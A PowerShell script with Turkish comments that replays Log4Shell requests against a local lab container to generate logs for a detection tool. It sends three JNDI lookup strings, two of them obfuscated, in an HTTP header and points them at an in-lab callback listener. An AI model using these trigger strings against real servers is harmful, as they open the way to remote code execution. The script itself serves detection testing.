# =============================================================================
# attack_replay.ps1 — Log4Shell saldirisinin IZOLE LAB'DA yeniden canlandirilmasi
# -----------------------------------------------------------------------------
# AMAC   : Zafiyetli uygulamaya (yalnizca 127.0.0.1:8080) Log4Shell IoC'si
#          iceren istekler gondererek tespit araci icin GERCEK log uretmek.
# KAPSAM : Hedef SADECE kendi lab konteynerinizdir. Baska hicbir sistem/IP
#          hedef alinmaz (yonerge kirmizi cizgisi).
# KANIT  : 1) uygulama erisim logu  2) fake-ldap'in urettigi conn.log
#
# Kullanim:
#   docker compose up -d
#   .\lab\attack_replay.ps1
# =============================================================================

$Target = "http://127.0.0.1:8080"
# Lab icindeki pasif dinleyici (payload servis etmez, yalnizca kaydeder):
$Callback = "172.28.0.9:1389"

Write-Host "[*] Hedef: $Target  (yalnizca izole lab)" -ForegroundColor Cyan

# Log4Shell'in bilindik tetikleyicisi: X-Api-Version basligi Log4j ile loglanir.
# Asagidaki yukler kamuya acik IoC'lerdir; kod/zararli yazilim icermez.
$payloads = @(
    '${jndi:ldap://' + $Callback + '/a}',                                   # duz imza
    '${${lower:j}ndi:${lower:l}dap://' + $Callback + '/b}',                 # gizlenmis
    '${${::-j}${::-n}${::-d}${::-i}:ldap://' + $Callback + '/c}'            # ::- varyanti
)

foreach ($p in $payloads) {
    Write-Host "[>] Gonderiliyor: $p"
    try {
        Invoke-WebRequest -Uri $Target -Headers @{ "X-Api-Version" = $p } `
            -UseBasicParsing -TimeoutSec 5 | Out-Null
    } catch {
        # Baglanti/zaman asimi onemli degil; amac logda iz birakmak.
        Write-Host "    (yanit beklenmiyor, log uretildi)" -ForegroundColor DarkGray
    }
    Start-Sleep -Milliseconds 400
}

Write-Host ""
Write-Host "[+] Bitti. Uretilen izler:" -ForegroundColor Green
Write-Host "    - Uygulama logu : docker logs lab-vuln-app"
Write-Host "    - Callback logu : lab\out\conn.log"
Write-Host ""
Write-Host "Sonra tespit araciyla tarayin:" -ForegroundColor Yellow
Write-Host "    python detector.py --conn lab\out\conn.log --pretty"
